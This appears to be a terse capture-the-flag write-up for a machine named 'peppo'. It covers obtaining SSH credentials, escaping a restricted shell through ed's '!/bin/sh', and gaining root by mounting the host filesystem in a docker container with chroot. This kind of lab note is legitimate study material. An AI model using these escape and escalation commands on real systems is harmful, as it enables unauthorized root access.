# foothold - 
get creds from Nmap!! (ssh)

eleanor@peppo:~$ ed
!/bin/sh
$ export PATH=/bin:/usr/bin
$ id

privesc is by docker - idea from 'id'

docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh